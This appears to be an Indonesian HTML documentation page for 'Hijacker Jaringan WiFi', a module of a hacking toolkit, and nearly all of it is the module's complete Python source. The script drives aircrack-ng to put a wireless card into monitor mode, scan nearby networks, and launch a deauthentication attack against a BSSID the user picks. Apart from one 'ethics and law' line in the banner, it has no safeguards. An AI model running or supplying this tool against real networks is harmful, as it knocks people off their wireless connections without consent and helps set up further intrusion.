<!DOCTYPE html>
<html lang="id">
<head>
  <meta charset="UTF-8">
  <title>Hijacker Jaringan WiFi | Ninja Toolkit</title>
  <style>
    body {
      background-color: #111;
      color: #eee;
      font-family: 'Courier New', Courier, monospace;
      padding: 30px;
    }
    h1, h2 {
      color: #f92672;
    }
    pre {
      background-color: #1e1e1e;
      padding: 20px;
      border-radius: 10px;
      overflow-x: auto;
      white-space: pre-wrap;
      word-wrap: break-word;
      color: #a6e22e;
    }
    .comment {
      color: #75715e;
    }
    .keyword {
      color: #66d9ef;
    }
    .string {
      color: #e6db74;
    }
    .function {
      color: #a6e22e;
    }
  </style>
</head>
<body>
  <h1>🔥 Hijacker Jaringan WiFi</h1>
  <h2>Submodul Ninja Toolkit</h2>
  <p>Versi HTML dokumentasi + kode Python utuh</p>

  <pre><code>
import os
import subprocess
import shutil
from rich.console import Console
from rich.panel import Panel
from rich.prompt import Prompt
from rich.table import Table
from rich import box

console = Console()

def clear_screen():
    os.system("clear" if os.name != "nt" else "cls")

def banner():
    clear_screen()
    console.print(
        Panel(
            "[bold red]📡 Ninja Toolkit - Hijacker Jaringan WiFi[/bold red]\\n[white]Deteksi, pantau, dan intervensi jaringan nirkabel (dalam batas etika & hukum).",
            box=box.DOUBLE,
            padding=(1, 2),
            border_style="bright_magenta",
        )
    )

def check_aircrack_tools():
    tools = ["airmon-ng", "airodump-ng", "aireplay-ng"]
    missing = []
    for tool in tools:
        if not shutil.which(tool):
            missing.append(tool)
    return missing

def list_wireless_interfaces():
    try:
        result = subprocess.check_output(["iwconfig"], stderr=subprocess.DEVNULL, text=True)
        interfaces = []
        for line in result.splitlines():
            if "IEEE 802.11" in line:
                iface = line.split()[0]
                interfaces.append(iface)
        return interfaces
    except Exception as e:
        console.print(f"[red]Gagal mendeteksi interface: {e}[/red]")
        return []

def start_monitor_mode(interface):
    try:
        subprocess.run(["airmon-ng", "start", interface], check=True)
        return f"{interface}mon"
    except subprocess.CalledProcessError:
        console.print("[red]❌ Gagal mengaktifkan mode monitor[/red]")
        return None

def scan_wifi_networks(monitor_iface):
    console.print("[cyan]🔍 Memindai jaringan WiFi selama 10 detik...[/cyan]")
    try:
        subprocess.run(["airodump-ng", "--band", "bg", "--output-format", "csv", "--write", "scan_results", monitor_iface], timeout=10)
        return "scan_results-01.csv"
    except subprocess.TimeoutExpired:
        subprocess.run(["pkill", "airodump-ng"])
        return "scan_results-01.csv"

def deauth_attack(target_bssid, monitor_iface, channel):
    console.print(f"[red]⚠️ Melakukan deauth ke target {target_bssid} di channel {channel}...[/red]")
    try:
        subprocess.run(["airmon-ng", "start", monitor_iface, channel])
        subprocess.run(["aireplay-ng", "--deauth", "10", "-a", target_bssid, monitor_iface])
    except Exception as e:
        console.print(f"[red]❌ Gagal menjalankan deauth: {e}[/red]")

def display_scan_results(csv_file):
    if not os.path.exists(csv_file):
        console.print("[red]❌ File hasil pemindaian tidak ditemukan.[/red]")
        return

    with open(csv_file, "r") as file:
        lines = file.readlines()

    table = Table(title="📶 Jaringan Terdeteksi", box=box.SQUARE, expand=True)
    table.add_column("BSSID", style="cyan", no_wrap=True)
    table.add_column("Channel", style="magenta")
    table.add_column("RSSI", style="yellow")
    table.add_column("Encryption", style="white")
    table.add_column("ESSID", style="green")

    parsing = False
    for line in lines:
        if line.startswith("BSSID"):
            parsing = True
            continue
        if parsing and line.strip() == "":
            break
        if parsing:
            parts = [x.strip() for x in line.split(",")]
            if len(parts) >= 14:
                table.add_row(parts[0], parts[3], parts[8], parts[5], parts[13])
    console.print(table)

def hijacker_wifi_menu():
    banner()

    interfaces = list_wireless_interfaces()
    if not interfaces:
        console.print("[red]⚠️ Tidak ada interface WiFi terdeteksi![/red]")
        return

    console.print("\\n[bold]🔌 Interface WiFi Terdeteksi:[/bold]")
    for i, iface in enumerate(interfaces, 1):
        console.print(f"[cyan]{i}. {iface}[/cyan]")

    choice = Prompt.ask("Pilih interface yang ingin digunakan", choices=[str(i) for i in range(1, len(interfaces)+1)])
    iface = interfaces[int(choice)-1]
    monitor_iface = start_monitor_mode(iface)

    if not monitor_iface:
        return

    scan_file = scan_wifi_networks(monitor_iface)
    display_scan_results(scan_file)

    lanjut = Prompt.ask("🔫 Ingin mencoba deauth attack ke salah satu jaringan? (y/n)", choices=["y", "n"], default="n")
    if lanjut == "y":
        bssid = Prompt.ask("Masukkan BSSID target")
        channel = Prompt.ask("Masukkan channel target (contoh: 6)")
        deauth_attack(bssid, monitor_iface, channel)

    console.input("\\n[bold cyan]Tekan Enter untuk kembali ke submenu...[/bold cyan]")
  </code></pre>
</body>
</html>
